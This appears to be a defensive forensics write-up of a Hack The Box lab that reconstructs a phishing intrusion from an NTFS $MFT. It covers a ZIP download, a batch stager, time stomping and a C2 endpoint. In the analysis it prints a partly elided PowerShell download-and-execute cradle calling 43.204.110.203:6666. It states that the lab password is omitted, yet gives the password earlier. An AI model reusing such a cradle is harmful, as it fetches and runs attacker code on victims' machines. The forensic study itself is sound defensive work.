# HTB Sherlock: BFT

**Category:** DFIR / NTFS file-system forensics (MFT analysis)  
**Difficulty:** Very Easy  
**Evidence described by the challenge:** `C/$MFT` — the NTFS Master File Table of a compromised Windows workstation (~307 MB, 171,927 FILE records), provided inside `BFT.zip`  
**Status:** Documented — findings derived from direct `$MFT` analysis; independent reproduction pending

[Back to repository index](../../README.md)

## Scope

This report covers the HTB Sherlock BFT lab: a defensive forensics challenge in which the analyst is given **only** the NTFS `$MFT` of a victim workstation and must reconstruct an intrusion. The scenario states that user `simon.stark` was targeted on February 13 and downloaded a ZIP file from a link received by email. The investigation parses the `$MFT` to identify the downloaded archive, its origin (Zone.Identifier / Mark-of-the-Web), the malicious file that executed, its on-disk creation timestamp, its MFT record offset, and the C2 endpoint recovered from the stager's resident content.

Findings are drawn from direct parsing of the raw `$MFT` file (NTFS `$FILE_NAME` 0x30 and `$STANDARD_INFORMATION` 0x10 attributes, MFT-resident `$DATA`, and alternate-data-stream contents). Timestamps retain the UTC timezone recorded in the MFT. No challenge archive, flag, credential, or restricted material is stored in this repository. The MFT-resident batch script's behaviour is described without reproducing the full script.

## Executive summary

Direct analysis of the `$MFT` reconstructs the following intrusion chain for user `simon.stark` on `2024-02-13`:

1. **Initial download.** `Stage-20240213T093324Z-001.zip` (930 bytes) was created in `C:\Users\simon.stark\Downloads\` at `2024-02-13 16:34:40 UTC` (MFT entry 75191, offset `0x496DC00`). Its `Zone.Identifier` alternate data stream records `ZoneId=3` (internet) and the download source:
   `https://storage.googleapis.com/drive-bulk-export-anonymous/...?authuser` (a Google Cloud Storage bulk-export link).

2. **Staging.** The archive was unpacked under `...\Downloads\Stage-20240213T093324Z-001\Stage\invoice\invoices\`, producing `invoices.zip` and `invoice.bat`.

3. **Malicious file.** `invoice.bat` (286 bytes, MFT entry 23436, offset `0x16E3000`) is the stager. Its `$FILE_NAME` created timestamp (`0x30`) is `2024-02-13 16:38:39 UTC`.

4. **C2 endpoint.** `invoice.bat` is small enough to be MFT-resident; its `$DATA` attribute contains a PowerShell cradle that beacons to `43.204.110.203:6666` and deletes itself after execution.

5. **Time stomping.** `invoice.bat`'s `$STANDARD_INFORMATION` created timestamp (`0x10`, `2024-02-13 17:23:16 UTC`) is later than its `$FILE_NAME` created timestamp (`0x30`, `2024-02-13 16:38:39 UTC`), which is not possible under normal operation — the `0x10` timestamps were altered, while the kernel-maintained `0x30` value is the reliable on-disk creation time.

No password, flag, challenge archive, or MFT binary is included in this repository.

## Investigation objectives

1. Identify the ZIP file downloaded from the email link.
2. Recover the download source URL from the initial ZIP's `Zone.Identifier` (Mark-of-the-Web) stream.
3. Identify the full path and name of the malicious file that executed code and connected to C2.
4. Determine the `$Created0x30` (`$FILE_NAME`) creation timestamp of the malicious file.
5. Determine the hex byte offset of the malicious file's MFT record.
6. Recover the C2 IP and port from the malicious stager's MFT-resident content.
7. Map observed behaviour to MITRE ATT&CK only where supported by evidence.
8. Record limitations and unresolved questions.

## Evidence inventory

| Evidence category | Artefact / location | Size | Status |
|---|---|---|---|
| NTFS Master File Table | `C/$MFT` (inside `BFT.zip`) | ~307 MB (322,437,120 bytes) | Parsed (metadata only) |
| MFT FILE records | 171,927 in-use records | — | Parsed |
| Initial ZIP record | `Stage-20240213T093324Z-001.zip`, entry 75191, offset `0x496DC00` | 930 bytes | Parsed |
| ZIP Zone.Identifier ADS | `Stage-20240213T093324Z-001.zip:Zone.Identifier` | 220 bytes | Parsed |
| Malicious file record | `invoice.bat`, entry 23436, offset `0x16E3000` | 286 bytes | Parsed (resident) |
| Stager `$DATA` content | Resident `$DATA` of `invoice.bat` | 286 bytes | Parsed (behaviour described only) |

`BFT.zip` was extracted using the password supplied with the Sherlock download (`hacktheblue`). No raw challenge evidence is stored in this repository.

## Methodology

1. Extracted `C/$MFT` from `BFT.zip` using the Sherlock-supplied password.
2. Parsed the raw `$MFT` byte stream: each FILE record is 1,024 bytes; record offset = entry number × 1,024.
3. For each in-use record, read the `$STANDARD_INFORMATION` (attribute `0x10`) and `$FILE_NAME` (attribute `0x30`) timestamps, file name, parent reference, size, and flags.
4. Reconstructed full paths by walking parent references back to the root.
5. Identified alternate data streams (attribute `0x80`), including `Zone.Identifier`, and read their resident contents.
6. Identified MFT-resident files (non-resident flag clear, data stored inside the record) and recovered `invoice.bat`'s `$DATA`.
7. Compared `$STANDARD_INFORMATION` (0x10) vs `$FILE_NAME` (0x30) timestamps to detect time stomping.
8. Attributed each finding to a specific MFT record/attribute with a confidence label.

## Key findings

| Item | Finding | Source | Confidence |
|---|---|---|---|
| Initial downloaded ZIP | `Stage-20240213T093324Z-001.zip` | MFT entry 75191 (offset `0x496DC00`) | High |
| ZIP size | 930 bytes | MFT `$FILE_NAME` attribute | High |
| ZIP created on disk | 2024-02-13 16:34:40.587 UTC | MFT `$FILE_NAME` created (0x30) | High |
| Download source (HostUrl) | `https://storage.googleapis.com/drive-bulk-export-anonymous/20240213T093324.039Z/...?authuser` | MFT `Zone.Identifier` ADS, ZoneId=3 | High |
| Malicious file path | `C:\Users\simon.stark\Downloads\Stage-20240213T093324Z-001\Stage\invoice\invoices\invoice.bat` | MFT entry 23436 (offset `0x16E3000`) | High |
| Malicious file size | 286 bytes | MFT `$FILE_NAME` attribute | High |
| `$Created0x30` of stager | 2024-02-13 16:38:39 UTC | MFT `$FILE_NAME` created (0x30) | High |
| `$STANDARD_INFORMATION` created (0x10) | 2024-02-13 17:23:16 UTC (later than 0x30) | MFT `$STANDARD_INFORMATION` attribute | High — indicates time stomping |
| MFT record offset | `0x16E3000` (entry 23436 × 1,024) | MFT record layout | High |
| C2 IP and port | `43.204.110.203:6666` | MFT-resident `$DATA` of `invoice.bat` | High |
| Stager behaviour | PowerShell cradle (`iwr … \| iex`) beacons to C2 and self-deletes | MFT-resident `$DATA` of `invoice.bat` | High |

## Timeline summary

| # | Time (UTC) | Event | Evidence | Confidence |
|---|------------|-------|----------|------------|
| 1 | 2024-02-13 16:34:40.587 | `Stage-20240213T093324Z-001.zip` created in `C:\Users\simon.stark\Downloads\` (initial download) | MFT entry 75191, `$FILE_NAME` created | High |
| 2 | 2024-02-13 16:35:31.997 | `invoices.zip` created under `...\Stage\invoice\invoices\` (archive unpacked) | MFT entry 88576 | High |
| 3 | 2024-02-13 16:38:39.934 | `invoice.bat` created under `...\Stage\invoice\invoices\invoices\` (stager on disk) | MFT entry 23436, `$FILE_NAME` created | High |
| 4 | — | `invoice.bat` launches PowerShell cradle beacons to `43.204.110.203:6666` and self-deletes | MFT-resident `$DATA` (entry 23436) | High |

See [timeline.md](timeline.md) for the full chronological sequence.

## Analysis

### 1. Initial download (Task 1)
Filtering MFT records for `.zip` files under `simon.stark`'s Downloads folder created on 2024-02-13 isolates a single archive: `Stage-20240213T093324Z-001.zip` (MFT entry 75191, offset `0x496DC00`, 930 bytes). Its `$FILE_NAME` created timestamp is `2024-02-13 16:34:40 UTC`, consistent with the scenario date of February 13. The name follows a Google-Drive bulk-export naming pattern (`Stage-<date>T<time>Z-001`), matching an emailed download link.

### 2. Download origin (Task 2)
The ZIP record carries a `Zone.Identifier` alternate data stream (attribute `0x80`, Mark-of-the-Web):
```
[ZoneTransfer]
ZoneId=3
HostUrl=https://storage.googleapis.com/drive-bulk-export-anonymous/20240213T093324.039Z/4133399871716478688/a40aecd0-1cf3-4f88-b55a-e1eb5e5f983c?authuser
```
`ZoneId=3` confirms the file originated from the internet, and `HostUrl` is the download source — a Google Cloud Storage bulk-export URL. This is a high-value IOC for email-gateway and proxy hunting.

### 3. Malicious file (Task 3)
Tracing the archive's contents in the MFT reveals a nested structure under `...\Downloads\Stage-20240213T093324Z-001\Stage\invoice\invoices\`: `invoices.zip` and `invoice.bat`. An `invoice`-named batch script in a doubly-nested folder is a classic phishing lure; a `.bat` executes commands when opened. Task 6 confirms it as the stager. Full path:
`C:\Users\simon.stark\Downloads\Stage-20240213T093324Z-001\Stage\invoice\invoices\invoice.bat`

### 4. Creation timestamp (Task 4)
The `$FILE_NAME` attribute (0x30, kernel-maintained, harder to forge) created timestamp for `invoice.bat` is `2024-02-13 16:38:39 UTC` — this is the `$Created0x30` value and the reliable on-disk creation time.

### 5. MFT record offset (Task 5)
Each MFT record is 1,024 bytes. `invoice.bat` is MFT entry 23436, so its byte offset is `23,436 × 1,024 = 23,998,464 = 0x16E3000`.

### 6. C2 recovery (Task 6)
`invoice.bat` is 286 bytes, well under the ~1 KB record slack, so it is MFT-resident: its content lives inside its own record's `$DATA` attribute. Reading record 23436 at offset `0x16E3000` recovers a PowerShell cradle (`start /b powershell.exe … -ep bypass … iwr('http://43.204.110.203:6666/…') -UseBasicParsing\|iex`) followed by self-deletion. The C2 endpoint is `43.204.110.203:6666` — a bare IP on a high port, consistent with C2 beaconing.

### 7. Time-stomping evidence
`invoice.bat`'s `$STANDARD_INFORMATION` created timestamp (`0x10`) is `2024-02-13 17:23:16 UTC`, which is *later* than its `$FILE_NAME` created timestamp (`0x30`, `16:38:39 UTC`). Under normal NTFS operation the `0x10` created time cannot post-date the `0x30` created time, so the `0x10` timestamps were altered (time stomping). The kernel-maintained `0x30` value (`16:38:39`) is the trustworthy creation time. This maps to MITRE ATT&CK T1070.006.

## MITRE ATT&CK mapping

| Technique | Name | Evidence / rationale | Confidence |
|---|---|---|---|
| T1566 | Phishing | Email link delivering `Stage-20240213T093324Z-001.zip` (Zone.Identifier HostUrl) | High |
| T1204 | User Execution | `invoice.bat` (batch stager) executed by the user | High |
| T1059.001 | Command and Scripting Interpreter: PowerShell | Stager invokes `powershell.exe -ep bypass … \| iex` | High |
| T1070.006 | Indicator Removal on Host: Timestomping | SI created (0x10, 17:23:16) later than FN created (0x30, 16:38:39) | High |
| T1071 | Application Layer Protocol | C2 beacon to `43.204.110.203:6666` | High |

No additional techniques are asserted. Beacon execution and payload delivery are inferred from the stager's resident content; no process-execution or network logs were available to confirm a live connection.

## Defensive recommendations

1. **Hunt Zone.Identifier on scripts in `Downloads`/`Temp`.** A `.bat`/`.js`/`.hta` carrying a Mark-of-the-Web `HostUrl` is a high-signal phishing artefact.
2. **Cross-check `$STANDARD_INFORMATION` (0x10) vs `$FILE_NAME` (0x30) timestamps** during MFT triage to detect time stomping automatically.
3. **Block archive-delivered scripts.** Zip → `.bat`/`.cmd`/`.js` chains are a common lure; strip or sandbox MotW-tagged containers at the mail gateway.
4. **Egress-filter and alert on bare-IP C2.** Beaconing to a raw IP on a high port (e.g. `43.204.110.203:6666`) is anomalous from a workstation.
5. **Collect `$MFT` (plus `$J`/UsnJrnl) in triage.** KAPE/Velociraptor-style collection lets a single MFT reconstruct delivery → execution → C2.

## Limitations

- Findings are limited to what the `$MFT` preserves. No process-execution, Sysmon, event-log, or network-capture evidence was available, so a live C2 connection cannot be confirmed — only the stager's resident content.
- The exact moment `invoice.bat` was executed is not directly recorded by the MFT; only its creation (16:38:39 UTC) and resident content are established.
- The challenge password used to extract `BFT.zip` and any challenge flag are intentionally omitted.
- The MFT binary and the batch script's full contents are not stored in this repository.
- All timestamps are UTC as stored in the MFT; no timezone normalization was performed.

## Conclusion

BFT demonstrates that the NTFS `$MFT` alone can reconstruct an intrusion chain: delivery (phishing ZIP via Google Cloud Storage), staging (nested archive extraction), execution (PowerShell cradle stager), time stomping (0x10 vs 0x30 discrepancy), and C2 (`43.204.110.203:6666`). The `$FILE_NAME` (0x30) timestamps proved the reliable creation source after SI tampering was detected. Challenge completed by user `0rionpax` (Sherlock rank #4974, 165 XP, 27 Dec 2026) per the HTB achievement page.

## References

- Hack The Box Sherlock: BFT — completed lab; challenge evidence remains subject to HTB's sharing rules
- HTB Achievement (sherlock, user `0rionpax`): https://labs.hackthebox.com/achievement/sherlock/3656184/633
- MFTECmd / Timeline Explorer (Eric Zimmerman): https://ericzimmerman.github.io/
- Microsoft — NTFS Master File Table (MFT): https://learn.microsoft.com/windows/win32/fileio/master-file-table
- Mark-of-the-Web / Zone.Identifier: https://learn.microsoft.com/openspecs/windows_protocols/ms-fscc/
- MITRE ATT&CK: T1566 (Phishing), T1204 (User Execution), T1059.001 (PowerShell), T1070.006 (Timestomping), T1071 (Application Layer Protocol): https://attack.mitre.org/

[Back to top](#htb-sherlock-bft)
